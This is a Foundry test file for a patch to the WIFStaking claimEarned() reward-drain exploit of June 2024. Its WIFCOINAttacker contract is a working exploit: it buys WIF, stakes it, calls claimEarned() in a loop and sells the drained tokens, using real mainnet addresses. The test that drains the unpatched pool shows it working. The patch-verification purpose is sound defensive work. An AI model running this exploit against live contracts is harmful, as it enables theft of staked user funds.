// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the WIFCOIN / WIFStaking claimEarned() drain (June 2024).
//
// The fix (patch/fix.diff): claimEarned() only pays a stake whose lock has ended and
// whose reward has not been paid yet (stakeAt >= endstakeAt marks a claimed stake: the
// existing `stakeAt = block.timestamp` write leaves exactly that behind), and unstake()
// pays no second reward for a claimed stake. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-06-WIFCOIN_ETH_exp --match-path test/WIFCOIN_ETH_patch.sol -vv

interface IWIFStaking {
    function stake(uint256 _stakingId, uint256 _amount) external;
    function unstake(uint256 _stakingId, uint256 _amount, uint256 _burnRate) external;
    function claimEarned(uint256 _stakingId, uint256 _burnRate) external;
    function earnedToken(uint256 _stakingId, address account) external view returns (uint256);
}

IWIFStaking constant WIF_STAKING = IWIFStaking(0xA1cE40702E15d0417a6c74D0bAB96772F36F4E99);
IERC20 constant WIF = IERC20(0xBFae33128ecF041856378b57adf0449181FFFDE7);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(payable(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D));

/// The DeFiHackLabs attack from test/WIFCOIN_ETH_exp.sol (inline in testExploit there),
/// moved into its own contract so it can run against both versions.
contract WIFCOINAttacker {
    receive() external payable {}

    function run() external payable {
        WIF.approve(address(ROUTER), type(uint256).max);
        WIF.approve(address(WIF_STAKING), type(uint256).max);
        address[] memory buyPath = new address[](2);
        buyPath[0] = ROUTER.WETH();
        buyPath[1] = address(WIF);
        address[] memory sellPath = new address[](2);
        sellPath[0] = buyPath[1];
        sellPath[1] = buyPath[0];

        ROUTER.swapExactETHForTokens{value: msg.value}(0, buyPath, address(this), block.timestamp);
        WIF_STAKING.stake(3, WIF.balanceOf(address(this)));
        while (true) {
            try WIF_STAKING.claimEarned(3, 10) {}
            catch {
                break;
            }
        }
        ROUTER.swapExactTokensForETH(WIF.balanceOf(address(this)), 0, sellPath, address(this), block.timestamp);
        payable(msg.sender).transfer(address(this).balance);
    }
}

contract WIFCOINPatchTest is Test {
    uint256 constant SEED = 0.3 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xa1ce40702e15d0417a6c74d0bab96772f36f4e99.hex";

    receive() external payable {}

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_103_189);
        vm.label(address(WIF_STAKING), "WIFStaking");
        vm.label(address(WIF), "WIF");
    }

    function _applyPatch() internal {
        vm.etch(address(WIF_STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _buyWif(address who, uint256 ethIn) internal returns (uint256 bought) {
        address[] memory path = new address[](2);
        path[0] = ROUTER.WETH();
        path[1] = address(WIF);
        vm.deal(who, ethIn);
        vm.prank(who);
        ROUTER.swapExactETHForTokens{value: ethIn}(0, path, who, block.timestamp);
        bought = WIF.balanceOf(who);
    }

    /// Control: the unpatched contract is drained (same attack, same fork block).
    function test_vulnerable_claimLoopDrainsStakingPool() public {
        uint256 poolBefore = WIF.balanceOf(address(WIF_STAKING));
        WIFCOINAttacker attacker = new WIFCOINAttacker();
        vm.deal(address(this), SEED);
        attacker.run{value: SEED}();
        uint256 poolAfter = WIF.balanceOf(address(WIF_STAKING));
        emit log_named_decimal_uint("vulnerable: WIFStaking WIF before", poolBefore, 9);
        emit log_named_decimal_uint("vulnerable: WIFStaking WIF after", poolAfter, 9);
        emit log_named_decimal_uint("vulnerable: attacker ETH out (0.3 in)", address(this).balance, 18);
        assertGt(address(this).balance, 3 ether, "vulnerable WIFStaking should be drained for > 3 ETH");
        assertLt(poolAfter, poolBefore / 100, "pool should be emptied");
    }

    /// The patched contract: the same attack harvests nothing and WIFStaking keeps its WIF.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = WIF.balanceOf(address(WIF_STAKING));
        WIFCOINAttacker attacker = new WIFCOINAttacker();
        vm.deal(address(this), SEED);

        // The first claimEarned() reverts (the fresh stake is locked), the loop breaks with
        // 0 WIF harvested, and the cash-out swap of 0 WIF reverts the whole run().
        vm.expectRevert(bytes("UniswapV2Library: INSUFFICIENT_INPUT_AMOUNT"));
        attacker.run{value: SEED}();

        emit log_named_decimal_uint("patched: WIFStaking WIF before", poolBefore, 9);
        emit log_named_decimal_uint("patched: WIFStaking WIF after", WIF.balanceOf(address(WIF_STAKING)), 9);
        emit log_named_decimal_uint("patched: attacker-side ETH", address(this).balance, 18);
        assertEq(WIF.balanceOf(address(WIF_STAKING)), poolBefore, "staking pool must keep its WIF");
        assertEq(address(this).balance, SEED, "no profit: the 0.3 ETH seed stays where it was");
        assertEq(WIF.balanceOf(address(attacker)), 0, "attacker holds no WIF");
    }

    /// Even with an immature stake in place, claimEarned() itself refuses to pay.
    function test_patched_lockedStakeCannotClaim() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = _buyWif(alice, 0.3 ether);
        vm.startPrank(alice);
        WIF.approve(address(WIF_STAKING), amount);
        WIF_STAKING.stake(3, amount);
        vm.expectRevert(bytes("There is no amount to claim"));
        WIF_STAKING.claimEarned(3, 10);
        vm.stopPrank();
    }

    /// The patch keeps staking working: after the 180-day lock the reward is claimable
    /// exactly once, and unstaking then returns the principal without paying it again.
    function test_patched_maturedRewardClaimedOnceThenUnstake() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = _buyWif(alice, 0.3 ether);
        vm.startPrank(alice);
        WIF.approve(address(WIF_STAKING), amount);
        WIF_STAKING.stake(3, amount);
        uint256 staked = amount; // WIF has no transfer fee here: the full amount is recorded
        assertEq(WIF.balanceOf(alice), 0);

        vm.warp(block.timestamp + 180 days);
        uint256 reward = (staked * 600) / 10000;
        uint256 net = reward - (reward * 10) / 100;
        assertEq(WIF_STAKING.earnedToken(3, alice), reward, "earnedToken shows the 6% reward");

        WIF_STAKING.claimEarned(3, 10);
        assertEq(WIF.balanceOf(alice), net, "6% reward minus the 10% burn, paid once");

        vm.expectRevert(bytes("There is no amount to claim"));
        WIF_STAKING.claimEarned(3, 10);

        WIF_STAKING.unstake(3, staked, 10);
        assertEq(WIF.balanceOf(alice), net + staked, "principal back, no second reward");
        vm.stopPrank();
        emit log_named_decimal_uint("patched: staked", staked, 9);
        emit log_named_decimal_uint("patched: reward received once (net of burn)", net, 9);
    }

    /// Unstaking a matured stake that was never claimed still pays its reward once.
    /// (Plan 3 is used throughout: the PoC's anvil_state.json snapshot only holds the
    /// storage the attack touched, so the other plans read as empty on this fork.)
    function test_patched_unstakeWithoutClaimPaysReward() public {
        _applyPatch();
        address bob = makeAddr("bob");
        uint256 amount = _buyWif(bob, 0.1 ether);
        vm.startPrank(bob);
        WIF.approve(address(WIF_STAKING), amount);
        WIF_STAKING.stake(3, amount);
        vm.warp(block.timestamp + 180 days);
        WIF_STAKING.unstake(3, amount, 25);
        vm.stopPrank();
        uint256 reward = (amount * 600) / 10000;
        assertEq(WIF.balanceOf(bob), amount + reward - (reward * 25) / 100, "principal + 6% reward minus 25% burn");
    }
}
